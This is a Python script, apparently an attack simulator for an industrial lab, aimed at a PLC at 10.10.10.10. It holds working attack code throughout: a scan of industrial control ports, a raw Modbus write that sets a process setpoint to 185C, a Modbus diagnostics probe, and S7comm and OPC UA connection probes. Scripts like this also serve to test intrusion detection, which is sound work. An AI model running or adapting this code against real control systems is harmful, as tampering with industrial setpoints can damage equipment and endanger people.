#!/usr/bin/env python3
import socket
import struct
import sys
import time

PLC_IP = "10.10.10.10"


def recon():
    for p in [21, 22, 80, 102, 443, 502, 1880, 4840, 20000, 44818]:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(0.3)
        if s.connect_ex((PLC_IP, p)) == 0:
            print(f"[RECON] Puerto abierto: {p}/tcp")
        s.close()
        time.sleep(0.05)


def tamper():
    frame = struct.pack(">HHHBBHH", 101, 0, 6, 1, 0x06, 1, 185)
    with socket.create_connection((PLC_IP, 502), timeout=2.0) as s:
        s.sendall(frame)
        print(f"[TAMPER FC06] Consigna 185C aceptada: {s.recv(256).hex()}")


def fc08():
    frame = struct.pack(">HHHBBHH", 102, 0, 6, 1, 0x08, 0, 0)
    with socket.create_connection((PLC_IP, 502), timeout=2.0) as s:
        s.sendall(frame)
        print(f"[DIAG FC08] Respuesta recibida: {s.recv(256).hex()}")


def s7opcua():
    cotp_cr = bytes([0x11, 0xE0, 0x00, 0x00, 0x00, 0x01, 0x00, 0xC1, 0x02, 0x01, 0x00, 0xC2, 0x02, 0x01, 0x02, 0xC0, 0x01, 0x0A])
    tpkt = bytes([0x03, 0x00]) + struct.pack(">H", 4 + len(cotp_cr))
    with socket.create_connection((PLC_IP, 102), timeout=2.0) as s:
        s.sendall(tpkt + cotp_cr)
        print(f"[S7COMM] COTP Confirm: {s.recv(256).hex()}")

    hel_body = struct.pack("<IIIII", 0, 65536, 65536, 16777216, 0) + b"\x00\x00\x00\x00"
    hel_pkt = b"HELF" + struct.pack("<I", 8 + len(hel_body)) + hel_body
    with socket.create_connection((PLC_IP, 4840), timeout=2.0) as s:
        s.sendall(hel_pkt)
        print(f"[OPC UA] ACK recibido: {s.recv(256)[:16]}")


if __name__ == "__main__":
    acciones = {"recon": recon, "tamper": tamper, "fc08": fc08, "s7opcua": s7opcua}
    if len(sys.argv) < 2 or sys.argv[1] not in acciones:
        print("Uso: python3 simulador_ataques.py [recon|tamper|fc08|s7opcua]")
        sys.exit(1)
    acciones[sys.argv[1]]()
